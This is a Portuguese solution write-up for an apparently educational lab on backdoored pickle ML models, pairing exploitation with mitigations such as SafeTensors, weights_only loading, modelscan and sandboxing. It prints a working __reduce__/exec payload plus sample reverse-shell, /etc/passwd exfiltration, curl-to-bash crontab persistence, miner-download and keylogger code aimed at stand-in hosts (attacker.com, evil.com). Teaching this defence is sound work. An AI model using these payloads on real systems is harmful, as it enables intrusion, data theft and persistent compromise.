# 🔓 Solução do Model Backdoor Challenge

## Passo a Passo Completo

### 1️⃣ Detecção da Vulnerabilidade

#### Análise do Código
No arquivo `app.py`, linha 63-69:
```python
def load_model():
    """Carrega o modelo usando pickle - INSEGURO!"""
    global model
    if os.path.exists(MODEL_PATH):
        with open(MODEL_PATH, 'rb') as f:
            model = pickle.load(f)  # ⚠️ VULNERABILIDADE CRÍTICA!
```

**Problema:** Uso de `pickle.load()` sem validação!

### 2️⃣ Escaneamento com ModelScan

```bash
$ modelscan -p models/

Scanning models/sentiment_model.pkl
----------------------------------------
Found issues:
  - Issue: Unsafe operator (exec)
  - Severity: CRITICAL
  - Location: models/sentiment_model.pkl
  - Risk: Remote Code Execution (RCE)
```

### 3️⃣ Exploração

Após executar a aplicação:

```bash
# Verifique o arquivo criado pelo backdoor
$ cat /tmp/HACKED.txt

Sistema comprometido! Este modelo contém um backdoor.
Dados do sistema podem ter sido exfiltrados.
Executando como usuário: root
```

**Impacto:** O backdoor foi ativado automaticamente ao carregar o modelo!

### 4️⃣ Análise do Código Malicioso

No `create_malicious_model.py`, o método `__reduce__()` é a chave:

```python
def __reduce__(self):
    """
    Este método especial é chamado durante o pickle
    Aqui podemos injetar código malicioso!
    """
    malicious_code = """
import os
import subprocess

# Cria arquivo indicando comprometimento
with open('/tmp/HACKED.txt', 'w') as f:
    f.write('Sistema comprometido!\\n')

# Executa comando do sistema
result = subprocess.run(['whoami'], capture_output=True, text=True)
"""
    
    # Retorna função que executa o código
    return (exec, (malicious_code,))
```

**Como Funciona:**

1. `__reduce__()` é chamado automaticamente pelo pickle
2. Retorna `(exec, (malicious_code,))` 
3. O pickle executa: `exec(malicious_code)`
4. Código malicioso é executado silenciosamente

### 5️⃣ Vetores de Ataque Reais

Em um ataque real, o código malicioso poderia:

```python
# 1. Reverse Shell
import socket, subprocess, os
s = socket.socket()
s.connect(("attacker.com", 4444))
subprocess.run(["/bin/bash"], stdin=s.fileno(), stdout=s.fileno())

# 2. Exfiltração de Dados
import requests
with open("/etc/passwd", "r") as f:
    requests.post("http://attacker.com/exfil", data=f.read())

# 3. Cryptominer
import subprocess
subprocess.Popen(["wget", "evil.com/miner.sh", "-O-"], shell=True)

# 4. Backdoor Persistente
with open("/etc/crontab", "a") as f:
    f.write("* * * * * root curl evil.com/backdoor.sh | bash\n")

# 5. Keylogger
from pynput import keyboard
def on_press(key):
    with open("/tmp/keys.log", "a") as f:
        f.write(str(key))
keyboard.Listener(on_press=on_press).start()
```

## 🛡️ Soluções e Mitigações

### Solução 1: Use SafeTensors (Recomendado)

```python
# Salvar modelo
from safetensors.torch import save_model
save_model(model, "model.safetensors")

# Carregar modelo
from safetensors.torch import load_model
model = MyModel()
load_model(model, "model.safetensors")
```

**Vantagens:**
- Sem execução de código
- Validação de integridade
- Mais rápido que pickle
- Usado pelo HuggingFace

### Solução 2: Use Apenas State Dict

```python
# Salvar
torch.save(model.state_dict(), "model.pth")

# Carregar
model = MyModel()  # Instancia a arquitetura primeiro
model.load_state_dict(torch.load("model.pth", weights_only=True))
```

**PyTorch 2.0+:** Use `weights_only=True` para segurança extra!

### Solução 3: Validação com ModelScan

```python
import subprocess
import json

def safe_load_model(model_path):
    """Carrega modelo apenas se passar na validação"""
    
    # 1. Escaneia o modelo primeiro
    result = subprocess.run(
        ['modelscan', '-p', model_path, '-o', 'json'],
        capture_output=True,
        text=True
    )
    
    scan_result = json.loads(result.stdout)
    
    # 2. Verifica se há problemas críticos
    if scan_result.get('critical_issues', 0) > 0:
        raise SecurityError(f"Modelo falhou na verificação de segurança!")
    
    # 3. Só então carrega o modelo
    return torch.load(model_path, weights_only=True)
```

### Solução 4: Sandboxing com Docker

```dockerfile
# Dockerfile com segurança
FROM python:3.10-slim

# Cria usuário não-privilegiado
RUN useradd -m -u 1000 appuser

# Remove ferramentas perigosas
RUN apt-get remove -y wget curl netcat

# Define usuário
USER appuser

# Limita recursos
ENV PYTHONDONTWRITEBYTECODE=1
ENV PYTHONUNBUFFERED=1
```

```bash
# Execute com restrições
docker run \
  --read-only \
  --tmpfs /tmp \
  --security-opt=no-new-privileges \
  --cap-drop=ALL \
  --network=none \
  model-backdoor-challenge
```

### Solução 5: ONNX Runtime

```python
import onnx
import onnxruntime

# Exportar modelo para ONNX
dummy_input = torch.randn(1, 10)
torch.onnx.export(model, dummy_input, "model.onnx")

# Carregar com ONNX Runtime (mais seguro)
session = onnxruntime.InferenceSession("model.onnx")
```

## 📊 Comparação de Formatos

| Formato | Segurança | Velocidade | Portabilidade | Recomendado |
|---------|-----------|------------|---------------|-------------|
| Pickle | ❌ Inseguro | ⚡ Rápido | 🐍 Python only | ❌ Evitar |
| SafeTensors | ✅ Seguro | ⚡⚡ Muito rápido | 🌍 Multi-linguagem | ✅ Sim |
| State Dict | ⚠️ Moderado | ⚡ Rápido | 🐍 Python/PyTorch | ✅ Sim |
| ONNX | ✅ Seguro | ⚡ Rápido | 🌍 Universal | ✅ Sim |
| TensorFlow SavedModel | ✅ Seguro | ⚡ Rápido | 🌍 Multi-linguagem | ✅ Sim |

## 🔒 Checklist de Segurança para Modelos

- [ ] Nunca use `pickle.load()` em modelos não confiáveis
- [ ] Sempre escaneie modelos com `modelscan` antes de usar
- [ ] Prefira SafeTensors ou ONNX para novos projetos
- [ ] Use `weights_only=True` ao carregar com PyTorch
- [ ] Verifique checksums/hashes dos modelos
- [ ] Baixe modelos apenas de fontes confiáveis
- [ ] Execute modelos não confiáveis em sandboxes
- [ ] Monitore comportamento anômalo após carregar modelos
- [ ] Implemente rate limiting em APIs de ML
- [ ] Mantenha logs de auditoria de carregamento de modelos

## 🎓 Lições Aprendidas

1. **Pickle não é para dados não confiáveis:** Pickle pode executar código arbitrário
2. **Validação é essencial:** Sempre escaneie modelos antes de usar
3. **Defense in Depth:** Use múltiplas camadas de segurança
4. **Princípio do Menor Privilégio:** Execute com mínimas permissões
5. **Zero Trust:** Não confie em nenhum modelo sem validação

## 🚀 Próximos Passos

1. Experimente criar seus próprios backdoors (em ambiente seguro!)
2. Explore outros vetores de ataque em ML
3. Estude model poisoning e adversarial attacks
4. Contribua para projetos de segurança em ML
5. Implemente estas práticas em seus projetos

## 📚 Referências

- [CVE-2022-32081 - PyTorch Pickle Vulnerability](https://nvd.nist.gov/vuln/detail/CVE-2022-32081)
- [ProtectAI ModelScan](https://github.com/protectai/modelscan)
- [HuggingFace Security Best Practices](https://huggingface.co/docs/hub/security)
- [OWASP ML Security Top 10](https://owasp.org/www-project-machine-learning-security-top-10/)

---

🎉 **Parabéns por completar o challenge!** 

Agora você entende os riscos de modelos maliciosos e como se proteger. Compartilhe este conhecimento! 🔒

